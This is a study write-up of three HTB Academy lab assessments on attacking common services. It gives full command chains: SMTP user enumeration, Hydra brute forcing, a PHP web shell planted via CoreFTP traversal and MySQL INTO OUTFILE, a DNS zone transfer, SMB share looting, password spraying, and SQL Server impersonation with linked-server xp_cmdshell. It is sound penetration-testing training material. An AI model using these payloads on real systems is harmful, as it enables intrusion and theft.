---
tags:
  - cpts
  - common-services
  - skills-assessment
  - ftp
  - smtp
  - dns
  - sql-server
  - smb
date: "2026-08-14"
status: complete
difficulty: mixed
---

# 🎯 Skills Assessment - Attacking Common Services

> [!ABSTRACT] Overview
> This document covers the complete **Skills Assessment Trilogy (Easy, Medium, Hard)** from HTB Academy's "Attacking Common Services" module. These practical exercises demonstrate **comprehensive attack chains** combining multiple service exploitation techniques, from basic web/FTP abuse to advanced Windows SQL Server linked server exploitation.

---

# 🟢 Skills Assessment - Easy Difficulty

> [!INFO] Objective & Scope
> **Target Domain:** `inlanefreight.htb`
> **Objective:** Assess the target server and obtain the contents of the `flag.txt` file.
> **Skills Tested:** Service enumeration, SMTP user enumeration, FTP credential attacks, CoreFTP directory traversal, MySQL file write.

## 🔍 Phase 1 & 2: Service Discovery & User Enumeration

> [!EXAMPLE] Initial Nmap Scan & SMTP Enumeration
> ```bash
> # Key Services Identified: FTP (21), SMTP (25), HTTP (80), HTTPS (443), MySQL (3306)
> nmap -A 10.129.203.7
> 
> # Download user list and enumerate via SMTP RCPT TO
> wget https://academy.hackthebox.com/storage/resources/users.zip && unzip users.zip
> smtp-user-enum -M RCPT -U users.list -D inlanefreight.htb -t 10.129.203.7
> ```
> **Discovery:** Valid user `fiona@inlanefreight.htb` discovered.

## 🔐 Phase 3 & 4: FTP Brute Force & Intelligence Gathering

> [!EXAMPLE] FTP Credential Attack
> ```bash
> # CRITICAL: Use -t 1 to avoid 550 connection errors on CoreFTP
> hydra -l fiona -P /usr/share/wordlists/rockyou.txt ftp://10.129.203.7 -u -t 1
> ```
> **Result:** Valid credentials `fiona:987654321` discovered.

> [!EXAMPLE] FTP Intelligence Gathering
> ```bash
> ftp 10.129.203.7
> # Login with fiona:987654321
> ftp> get WebServersInfo.txt
> ```
> **Key Intel from `WebServersInfo.txt`:**
> - **CoreFTP:** Directory `C:\CoreFTP`, Ports 21 & 443.
> - **Apache:** Directory `C:\xampp\htdocs\`, Ports 80 & 4443.

## 🚀 Phase 5 & 6: Exploitation (Web Shell Deployment)

> [!ATTENTION] Method 1: CoreFTP Directory Traversal (CVE-2022-22836)
> CoreFTP Server build 725 allows directory traversal via an HTTP PUT request.
> ```bash
> # Upload web shell to Apache web root via HTTPS traversal
> curl -k -X PUT -H "Host: 10.129.203.7" --basic -u fiona:987654321 \
>   --data-binary '<?php echo shell_exec($_GET["c"]);?>' \
>   --path-as-is https://10.129.203.7/../../../../../../xampp/htdocs/shell.php
> ```

> [!ATTENTION] Method 2: MySQL File Write (`INTO OUTFILE`)
> ```bash
> mysql -u fiona -p987654321 -h 10.129.203.7
> ```
> ```sql
> -- Check if file write is allowed (Empty = Allowed)
> show variables like "secure_file_priv";
> 
> -- Write web shell directly to Apache root
> SELECT "<?php echo shell_exec($_GET['c']);?>" INTO OUTFILE 'C:/xampp/htdocs/shell.php';
> ```

## 🎯 Phase 7: Flag Extraction

> [!SUCCESS] Web Shell Execution
> ```bash
> curl -w "\n" "http://10.129.203.7/shell.php?c=type%20C:\\users\\administrator\\desktop\\flag.txt"
> ```
> **✅ Flag Obtained:** `HTB{...}`

---

# 🟡 Skills Assessment - Medium Difficulty

> [!INFO] Objective & Scope
> **Target Domain:** `inlanefreight.htb`
> **Objective:** Assess the target server and find the `flag.txt` file.
> **Skills Tested:** DNS zone transfers, vHost enumeration, anonymous FTP, POP3 brute force, SSH key extraction.

## 🔍 Phase 1 & 2: DNS Zone Transfer & vHost Discovery

> [!EXAMPLE] DNS AXFR & Internal Service Discovery
> ```bash
> # DNS Zone Transfer
> dig AXFR inlanefreight.htb @10.129.183.208
> ```
> **Discovery:** `int-ftp.inlanefreight.htb` points to `127.0.0.1`.
> ```bash
> # Add to /etc/hosts to route traffic to the target IP
> sudo sh -c 'echo "10.129.183.208 int-ftp.inlanefreight.htb" >> /etc/hosts'
> 
> # Scan the internal vHost
> nmap -p- -T4 -A int-ftp.inlanefreight.htb
> ```
> **Discovery:** ProFTPD server running on non-standard port **30021**.

## 📂 Phase 3 & 4: Anonymous FTP & POP3 Brute Force

> [!EXAMPLE] Anonymous FTP & POP3 Attack
> ```bash
> # Connect to internal FTP
> ftp int-ftp.inlanefreight.htb 30021
> # User: anonymous | Pass: test@test.com
> ftp> cd simon
> ftp> get mynotes.txt
> ```
> **Intel:** `mynotes.txt` contains a custom password list for user `simon`.
> ```bash
> # Brute force POP3 (Port 110) with the custom list
> hydra -l simon -P mynotes.txt pop3://10.129.183.208
> ```
> **Result:** Valid credentials `simon:8Ns8j1b!23hs4921smHzwn`.

## 📧 Phase 5 & 6: POP3 Email Access & SSH Key Extraction

> [!EXAMPLE] Manual POP3 Interaction
> ```bash
> nc -nv 10.129.183.208 110
> user simon
> pass 8Ns8j1b!23hs4921smHzwn
> list
> retr 1
> ```
> **Discovery:** Email contains an **OpenSSH Private Key** for `simon`.

> [!EXAMPLE] SSH Key Formatting & Login
> The key from the email has spaces instead of newlines. Fix it using `sed`:
> ```bash
> echo '-----BEGIN OPENSSH PRIVATE KEY----- b3BlbnNzaC1rZXktdjE... -----END OPENSSH PRIVATE KEY-----' | sed 's/ /\n/g' > id_rsa
> chmod 600 id_rsa
> 
> # SSH into the target
> ssh -i id_rsa simon@10.129.183.208
> ```

## 🎯 Phase 7: Flag Extraction

> [!SUCCESS] Final Flag Retrieval
> ```bash
> simon@lin-medium:~$ cat flag.txt
> ```
> **✅ Flag Obtained:** `HTB{...}`

---

# 🔴 Skills Assessment - Hard Difficulty

> [!INFO] Objective & Scope
> **Target Domain:** Windows environment (`WIN-HARD`)
> **Objective:** Retrieve user files and obtain the administrator flag.
> **Skills Tested:** SMB enumeration, custom wordlist attacks, RDP authentication, SQL Server impersonation, Linked Server exploitation, `xp_cmdshell`.

## 📂 Phase 1 & 2: SMB Enumeration & File Collection

> [!EXAMPLE] SMB Null Session & File Download
> ```bash
> # List shares anonymously
> smbclient -N -L 10.129.112.104
> 
> # Access the 'Home' share
> smbclient -N //10.129.112.104/Home
> smb: \> cd IT\Fiona\
> smb: \IT\Fiona\> get creds.txt
> smb: \IT\Simon\> get random.txt
> smb: \IT\John\> mget *
> ```
> **Intel:** Downloaded `creds.txt`, `random.txt`, `information.txt`, `notes.txt`, `secrets.txt`.

## 🔐 Phase 3 & 4: Custom Wordlist & RDP Access

> [!EXAMPLE] CrackMapExec SMB Spraying
> ```bash
> # Combine all downloaded text files into a custom wordlist
> cat creds.txt secrets.txt random.txt information.txt notes.txt > passwords.txt
> 
> # Spray against known users (fiona, simon, john)
> sudo cme smb 10.129.112.104 -u fiona -p passwords.txt
> ```
> **Result:** Valid credentials `fiona:48Ns72!bns74@S84NNNSl`.

> [!EXAMPLE] RDP Access
> ```bash
> xfreerdp /v:10.129.112.104 /u:fiona /p:'48Ns72!bns74@S84NNNSl' /cert-ignore
> ```

## 🗄️ Phase 5 & 6: SQL Server Impersonation & Linked Servers

> [!EXAMPLE] SQLCMD & Impersonation Discovery
> Open PowerShell on the RDP session and connect to the local SQL Server:
> ```powershell
> SQLCMD.EXE -S WIN-HARD
> ```
> ```sql
> -- Find users we can impersonate
> SELECT distinct b.name FROM sys.server_permissions a 
> INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id 
> WHERE a.permission_name = 'IMPERSONATE';
> -- Result: john, simon
> 
> -- Find Linked Servers
> SELECT srvname, isremote FROM sysservers;
> -- Result: LOCAL.TEST.LINKED.SRV
> ```

> [!EXAMPLE] Linked Server Exploitation
> ```sql
> -- Impersonate 'john' and check privileges on the linked server
> EXECUTE AS LOGIN = 'john';
> EXECUTE('select @@servername, system_user, is_srvrolemember(''sysadmin'')') AT [LOCAL.TEST.LINKED.SRV];
> -- Result: testadmin, 1 (Sysadmin on the linked server!)
> ```

## 💻 Phase 7: xp_cmdshell & Flag Extraction

> [!EXAMPLE] Enable xp_cmdshell on Linked Server
> ```sql
> EXECUTE('EXECUTE sp_configure ''show advanced options'', 1; RECONFIGURE; EXECUTE sp_configure ''xp_cmdshell'', 1; RECONFIGURE') AT [LOCAL.TEST.LINKED.SRV];
> ```

> [!SUCCESS] Remote Command Execution
> ```sql
> -- Read the flag from the linked server's Administrator desktop
> EXECUTE('xp_cmdshell ''type c:\users\administrator\desktop\flag.txt''') AT [LOCAL.TEST.LINKED.SRV];
> ```
> **✅ Flag Obtained:** `HTB{...}`

---

## 📊 Complete Skills Assessment Comparison

> [!CHECK] Difficulty Progression & Skills Matrix
> | **Level** | **Attack Chain Length** | **Key Services** | **Core Techniques** |
> |---|---|---|---|
> | **Easy** | 7 Phases | FTP, SMTP, HTTP, MySQL | SMTP Enum, FTP Brute Force, Dir Traversal, MySQL `INTO OUTFILE` |
> | **Medium** | 10 Phases | DNS, FTP, POP3, SSH | DNS AXFR, vHost Routing, POP3 Brute Force, SSH Key Extraction |
> | **Hard** | 13 Phases | SMB, RDP, SQL Server | SMB Null Session, Custom Wordlists, SQL Impersonation, Linked Servers |

> [!TLDR] Key Takeaways for CPTS Exam
> 1. **Intelligence is King:** Always read files found on FTP/SMB shares. They often contain passwords, directory paths, or SSH keys required for the next phase.
> 2. **Think Outside the Standard Ports:** Internal services might be hidden behind vHosts (DNS AXFR) or running on non-standard ports (e.g., FTP on 30021).
> 3. **Database Chaining:** MySQL `secure_file_priv` can lead to instant RCE via web shells. SQL Server Linked Servers combined with `IMPERSONATE` and `xp_cmdshell` are a classic path to Domain/Server Admin.
> 4. **Tool Limitations:** Be aware of tool quirks (e.g., Hydra needing `-t 1` for CoreFTP, or SSH keys needing newline formatting via `sed`).